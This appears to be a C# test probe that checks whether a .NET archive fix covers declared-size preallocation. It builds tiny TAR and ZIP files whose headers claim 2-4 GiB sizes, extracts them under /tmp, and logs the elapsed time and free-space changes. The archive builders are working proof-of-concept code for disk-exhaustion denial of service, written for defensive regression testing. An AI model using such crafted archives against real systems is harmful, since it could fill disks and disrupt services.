// H38-G — inert, sanitized archive declared-size preallocation probe.
//
// Question: did the December 2026 stored-ZIP size-metadata fix (CVE-2026-133285 / CWE-130) cover the
// declared-size preallocation sinks of BOTH in-box archive APIs? Every arm here is a 2.5-4 KiB in-memory
// archive whose metadata lies about one size field; the probe extracts it with the public API and prints
// only measurements (exception type, elapsed ms, free-space delta, file lengths). No network, no external
// input, no secrets, no customer data; all temp trees under /tmp and deleted on exit.
using System;
using System.Buffers.Binary;
using System.Diagnostics;
using System.Formats.Tar;
using System.IO;
using System.IO.Compression;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

internal static class H38G
{
    private const int Block = 512;
    private const long MiB = 1024L * 1024L;
    private const long GiB = 1024L * MiB;

    private static string _root = "";

    private static int Main()
    {
        Console.WriteLine("H38G_PROBE_START");
        Console.WriteLine($"RUNTIME={Environment.Version} FRAMEWORK={RuntimeInformation.FrameworkDescription} OS={RuntimeInformation.OSDescription}");
        Console.WriteLine($"TAR_ASSEMBLY={typeof(TarReader).Assembly.GetName().Version} ZIPFILE_ASSEMBLY={typeof(ZipFile).Assembly.GetName().Version} ZIP_ASSEMBLY={typeof(ZipArchive).Assembly.GetName().Version}");

        _root = Path.Combine(Path.GetTempPath(), "h38g-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(_root);
        Console.WriteLine($"TMPROOT={_root} FREE_BYTES_BEFORE={FreeBytes(_root)}");
        try
        {
            RunAll();
        }
        catch (Exception ex)
        {
            Console.WriteLine($"FATAL={OneLine(ex)}");
        }
        finally
        {
            TryDelete(_root);
        }
        Console.WriteLine($"FREE_BYTES_AFTER_CLEANUP={FreeBytes(Path.GetTempPath())}");
        Console.WriteLine("H38G_PROBE_END");
        return 0;
    }

    private static void RunAll()
    {
        if (FreeBytes(_root) < 8L * GiB)
        {
            Console.WriteLine("SKIP=LOW_FREE_BYTES");
            return;
        }

        // ---- TAR arms (the same shapes the lane already measured, re-pinned on the newest trains) ----
        TarExtractArm("tar_plain_benign", BuildPlainTar("benign.txt", "h38g-benign-payload"), "benign.txt");
        byte[] pax = BuildPaxDeclaredSizeTar("pax-prealloc.bin", 2 * GiB);
        TarExtractArm("tar_pax_declared_2GiB_no_data", pax, "pax-prealloc.bin");
        TarReaderArm("tar_pax_declared_2GiB_copyData_true", pax);

        // ---- ZIP arms (the December 2026 fix surface) ----
        ZipExtractArm("zip_plain_benign", BuildStoredZip("benign.txt", Encoding.ASCII.GetBytes("h38g-benign-payload"), declaredUncompressed: -1), "benign.txt");
        byte[] zdos = BuildStoredZip("stored-size.bin", new byte[1024], declaredUncompressed: 2L * GiB);
        ZipReadbackArm("zip_stored_2GiB_readback", zdos);
        ZipExtractArm("zip_stored_declared_2GiB", zdos, "stored-size.bin");
        ZipExtractFileArm("zip_extractfile_stored_2GiB", zdos, "single-entry.bin");
        if (FreeBytes(_root) > 12L * GiB)
        {
            ZipExtractArm("zip_stored_declared_4GiB_1", BuildStoredZip("stored-size4.bin", new byte[1024], declaredUncompressed: 4294967295L), "stored-size4.bin");
        }
        else
        {
            Console.WriteLine("ARM=zip_stored_declared_4GiB_1 SKIP=LOW_FREE_BYTES");
        }
    }

    private static void TarExtractArm(string name, byte[] archive, string expectedName)
    {
        string dir = Path.Combine(_root, name);
        Directory.CreateDirectory(dir);
        string path = Path.Combine(_root, name + ".tar");
        File.WriteAllBytes(path, archive);

        long freeBefore = FreeBytes(_root);
        long minFree = freeBefore;
        var stop = new bool[1];
        var sampler = new Thread(() =>
        {
            while (!Volatile.Read(ref stop[0]))
            {
                long f = FreeBytes(_root);
                if (f >= 0 && f < minFree) minFree = f;
                Thread.Sleep(1);
            }
        });
        sampler.IsBackground = true;
        sampler.Start();

        string status;
        var sw = Stopwatch.StartNew();
        try
        {
            using (FileStream fs = File.OpenRead(path))
            {
                TarFile.ExtractToDirectory(fs, dir, false);
            }
            status = "ok";
        }
        catch (Exception ex)
        {
            status = OneLine(ex);
        }
        sw.Stop();
        Volatile.Write(ref stop[0], true);
        sampler.Join();

        long freeAfter = FreeBytes(_root);
        Console.WriteLine($"ARM={name} KIND=tar ARCHIVE_BYTES={archive.Length} DECLARED=2147483648 STATUS={status} ELAPSED_MS={sw.ElapsedMilliseconds} {DescribeFiles(dir, expectedName)} FREE_DELTA={freeBefore - freeAfter} MIN_FREE_DELTA={freeBefore - minFree}");
        TryDelete(dir);
        TryDeleteFile(path);
    }

    private static void TarReaderArm(string name, byte[] archive)
    {
        string path = Path.Combine(_root, name + ".tar");
        File.WriteAllBytes(path, archive);
        string status;
        long entryLen = -1;
        try
        {
            using FileStream fs = File.OpenRead(path);
            using var reader = new TarReader(fs);
            TarEntry? entry = reader.GetNextEntry(copyData: true);
            entryLen = entry?.Length ?? -1;
            status = entry == null ? "no_entry" : "ok";
        }
        catch (Exception ex)
        {
            status = OneLine(ex);
        }
        Console.WriteLine($"ARM={name} KIND=tar-reader ARCHIVE_BYTES={archive.Length} STATUS={status} ENTRY_LEN={entryLen}");
        TryDeleteFile(path);
    }

    private static void ZipExtractArm(string name, byte[] archive, string expectedName)
    {
        string dir = Path.Combine(_root, name);
        Directory.CreateDirectory(dir);
        string path = Path.Combine(_root, name + ".zip");
        File.WriteAllBytes(path, archive);

        long freeBefore = FreeBytes(_root);
        long minFree = freeBefore;
        var stop = new bool[1];
        var sampler = new Thread(() =>
        {
            while (!Volatile.Read(ref stop[0]))
            {
                long f = FreeBytes(_root);
                if (f >= 0 && f < minFree) minFree = f;
                Thread.Sleep(1);
            }
        });
        sampler.IsBackground = true;
        sampler.Start();

        string status;
        var sw = Stopwatch.StartNew();
        try
        {
            ZipFile.ExtractToDirectory(path, dir);
            status = "ok";
        }
        catch (Exception ex)
        {
            status = OneLine(ex);
        }
        sw.Stop();
        Volatile.Write(ref stop[0], true);
        sampler.Join();

        long freeAfter = FreeBytes(_root);
        Console.WriteLine($"ARM={name} KIND=zip ARCHIVE_BYTES={archive.Length} DECLARED=2147483648 STATUS={status} ELAPSED_MS={sw.ElapsedMilliseconds} {DescribeFiles(dir, expectedName)} FREE_DELTA={freeBefore - freeAfter} MIN_FREE_DELTA={freeBefore - minFree}");
        TryDelete(dir);
        TryDeleteFile(path);
    }

    private static string DescribeFiles(string dir, string expectedName)
    {
        string[] files = Directory.GetFiles(dir, "*", SearchOption.AllDirectories);
        var sb = new StringBuilder();
        sb.Append("FILES=").Append(files.Length);
        int shown = 0;
        foreach (string f in files)
        {
            if (shown >= 3) break;
            string rel = Path.GetRelativePath(dir, f).Replace('\\', '/');
            sb.Append(" F").Append(shown).Append('=').Append(rel).Append(':').Append(new FileInfo(f).Length);
            shown++;
        }
        string expected = Path.Combine(dir, expectedName);
        sb.Append(" EXPECTED_EXISTS=").Append(File.Exists(expected) ? "True" : "False");
        if (File.Exists(expected))
        {
            sb.Append(" EXPECTED_LEN=").Append(new FileInfo(expected).Length);
        }
        return sb.ToString();
    }

    // ---------------- TAR builders (PAX 'x' header overriding the regular header's size) ----------------

    private static byte[] BuildPlainTar(string name, string text)
    {
        byte[] data = Encoding.ASCII.GetBytes(text);
        using var ms = new MemoryStream();
        WriteTarEntry(ms, TarHeader(name, data.Length, (byte)'0'), data);
        WriteTarEnd(ms);
        return ms.ToArray();
    }

    private static byte[] BuildPaxDeclaredSizeTar(string name, long declaredSize)
    {
        byte[] paxData = Encoding.ASCII.GetBytes(PaxRecord("size", declaredSize.ToString()));
        using var ms = new MemoryStream();
        WriteTarEntry(ms, TarHeader("PaxHeaders/pa", paxData.Length, (byte)'x'), paxData);
        WriteTarEntry(ms, TarHeader(name, 0, (byte)'0'), Array.Empty<byte>());
        WriteTarEnd(ms);
        return ms.ToArray();
    }

    private static byte[] TarHeader(string name, long size, byte type)
    {
        byte[] h = new byte[Block];
        WriteAscii(h, 0, 100, name);
        WriteOctal(h, 100, 8, 420);
        WriteOctal(h, 108, 8, 0);
        WriteOctal(h, 116, 8, 0);
        WriteOctal(h, 124, 12, size);
        WriteOctal(h, 136, 12, 0);
        for (int i = 148; i < 156; i++) h[i] = 0x20;
        h[156] = type;
        WriteAscii(h, 257, 6, "ustar");
        WriteAscii(h, 263, 2, "00");
        WriteAscii(h, 265, 32, "root");
        WriteAscii(h, 297, 32, "root");
        WriteOctal(h, 329, 8, 0);
        WriteOctal(h, 337, 8, 0);
        long sum = 0;
        for (int i = 0; i < Block; i++) sum += h[i];
        string oct = Convert.ToString(sum, 8).PadLeft(6, '0');
        for (int i = 0; i < 6; i++) h[148 + i] = (byte)oct[i];
        h[154] = 0;
        h[155] = 0x20;
        return h;
    }

    private static void WriteTarEntry(Stream s, byte[] header, byte[] data)
    {
        s.Write(header, 0, header.Length);
        if (data.Length > 0) s.Write(data, 0, data.Length);
        int pad = (Block - (data.Length % Block)) % Block;
        for (int i = 0; i < pad; i++) s.WriteByte(0);
    }

    private static void WriteTarEnd(Stream s)
    {
        for (int i = 0; i < 2 * Block; i++) s.WriteByte(0);
    }

    private static string PaxRecord(string key, string value)
    {
        string body = key + "=" + value + "\n";
        int total = body.Length + 2;
        while (true)
        {
            int digits = total.ToString().Length;
            int next = body.Length + 1 + digits;
            if (next == total) break;
            total = next;
        }
        return total.ToString() + " " + body;
    }

    private static void WriteAscii(byte[] buf, int off, int len, string s)
    {
        byte[] b = Encoding.ASCII.GetBytes(s);
        if (b.Length > len) throw new InvalidOperationException("tar field overflow: " + s);
        Array.Copy(b, 0, buf, off, b.Length);
    }

    private static void WriteOctal(byte[] buf, int off, int len, long value)
    {
        if (value < 0) throw new InvalidOperationException("negative octal value");
        string s = Convert.ToString(value, 8);
        if (s.Length > len - 1) throw new InvalidOperationException("octal field overflow: " + value);
        s = s.PadLeft(len - 1, '0');
        for (int i = 0; i < len - 1; i++) buf[off + i] = (byte)s[i];
        buf[off + len - 1] = 0;
    }

    // ---------------- ZIP builder (stored entry; CD declares an uncompressed size that lies) ----------------

    private static byte[] BuildStoredZip(string name, byte[] data, long declaredUncompressed)
    {
        if (declaredUncompressed < 0) declaredUncompressed = data.Length;
        if (declaredUncompressed > uint.MaxValue) throw new InvalidOperationException("declared size does not fit uint");
        uint crc = Crc32(data);
        byte[] nameBytes = Encoding.ASCII.GetBytes(name);
        using var ms = new MemoryStream();
        using var w = new BinaryWriter(ms);

        // Local file header
        w.Write(0x04034b50u);
        w.Write((ushort)20);
        w.Write((ushort)0);
        w.Write((ushort)0);       // stored
        w.Write((ushort)0);       // time
        w.Write((ushort)0x21);    // date 1980-01-01
        w.Write(crc);
        w.Write((uint)data.Length);
        w.Write((uint)declaredUncompressed);
        w.Write((ushort)nameBytes.Length);
        w.Write((ushort)0);
        w.Write(nameBytes);
        w.Write(data);

        long cdOffset = ms.Position;

        // Central directory file header
        w.Write(0x02014b50u);
        w.Write((ushort)20);      // version made by
        w.Write((ushort)20);      // version needed
        w.Write((ushort)0);       // flags
        w.Write((ushort)0);       // method stored
        w.Write((ushort)0);       // time
        w.Write((ushort)0x21);    // date
        w.Write(crc);
        w.Write((uint)data.Length);
        w.Write((uint)declaredUncompressed);
        w.Write((ushort)nameBytes.Length);
        w.Write((ushort)0);       // extra len
        w.Write((ushort)0);       // comment len
        w.Write((ushort)0);       // disk start
        w.Write((ushort)0);       // internal attrs
        w.Write(0u);              // external attrs
        w.Write(0u);              // local header offset
        w.Write(nameBytes);

        long cdSize = ms.Position - cdOffset;

        // End of central directory
        w.Write(0x06054b50u);
        w.Write((ushort)0);
        w.Write((ushort)0);
        w.Write((ushort)1);
        w.Write((ushort)1);
        w.Write((uint)cdSize);
        w.Write((uint)cdOffset);
        w.Write((ushort)0);
        w.Flush();
        return ms.ToArray();
    }

    private static uint Crc32(ReadOnlySpan<byte> data)
    {
        uint crc = 0xFFFFFFFFu;
        foreach (byte b in data)
        {
            crc ^= b;
            for (int i = 0; i < 8; i++)
            {
                crc = (crc & 1) != 0 ? (crc >> 1) ^ 0xEDB88320u : crc >> 1;
            }
        }
        return ~crc;
    }

    private static void ZipReadbackArm(string name, byte[] archive)
    {
        string path = Path.Combine(_root, name + ".zip");
        File.WriteAllBytes(path, archive);
        string status;
        long declaredLength = -1, compressedLength = -1, copied = -1;
        try
        {
            using ZipArchive za = ZipFile.OpenRead(path);
            ZipArchiveEntry e = za.Entries[0];
            declaredLength = e.Length;
            compressedLength = e.CompressedLength;
            long n = 0;
            using (Stream s = e.Open())
            {
                byte[] buf = new byte[81920];
                int r;
                while ((r = s.Read(buf, 0, buf.Length)) > 0) n += r;
            }
            copied = n;
            status = "ok";
        }
        catch (Exception ex)
        {
            status = OneLine(ex);
        }
        Console.WriteLine($"ARM={name} KIND=zip-readback ARCHIVE_BYTES={archive.Length} STATUS={status} ENTRY_LENGTH={declaredLength} ENTRY_COMPRESSED={compressedLength} COPIED={copied}");
        TryDeleteFile(path);
    }

    private static void ZipExtractFileArm(string name, byte[] archive, string fileName)
    {
        string dir = Path.Combine(_root, name);
        Directory.CreateDirectory(dir);
        string path = Path.Combine(_root, name + ".zip");
        string dest = Path.Combine(dir, fileName);
        File.WriteAllBytes(path, archive);
        long freeBefore = FreeBytes(_root);
        string status;
        var sw = Stopwatch.StartNew();
        try
        {
            using ZipArchive za = ZipFile.OpenRead(path);
            za.Entries[0].ExtractToFile(dest, overwrite: false);
            status = "ok";
        }
        catch (Exception ex)
        {
            status = OneLine(ex);
        }
        sw.Stop();
        long freeAfter = FreeBytes(_root);
        Console.WriteLine($"ARM={name} KIND=zip-extractfile ARCHIVE_BYTES={archive.Length} STATUS={status} ELAPSED_MS={sw.ElapsedMilliseconds} {DescribeFiles(dir, fileName)} FREE_DELTA={freeBefore - freeAfter}");
        TryDelete(dir);
        TryDeleteFile(path);
    }

    // ---------------- helpers ----------------

    private static long FreeBytes(string path)
    {
        try
        {
            string full = Path.GetFullPath(path);
            string root = Path.GetPathRoot(full) ?? "/";
            return new DriveInfo(root).AvailableFreeSpace;
        }
        catch
        {
            return -1;
        }
    }

    private static void TryDelete(string dir)
    {
        try { if (Directory.Exists(dir)) Directory.Delete(dir, recursive: true); } catch { }
    }

    private static void TryDeleteFile(string path)
    {
        try { if (File.Exists(path)) File.Delete(path); } catch { }
    }

    private static string OneLine(Exception ex)
    {
        string msg = ex.Message.Replace('\n', ' ').Replace('\r', ' ');
        if (msg.Length > 180) msg = msg.Substring(0, 180);
        return ex.GetType().Name + ":" + msg;
    }
}
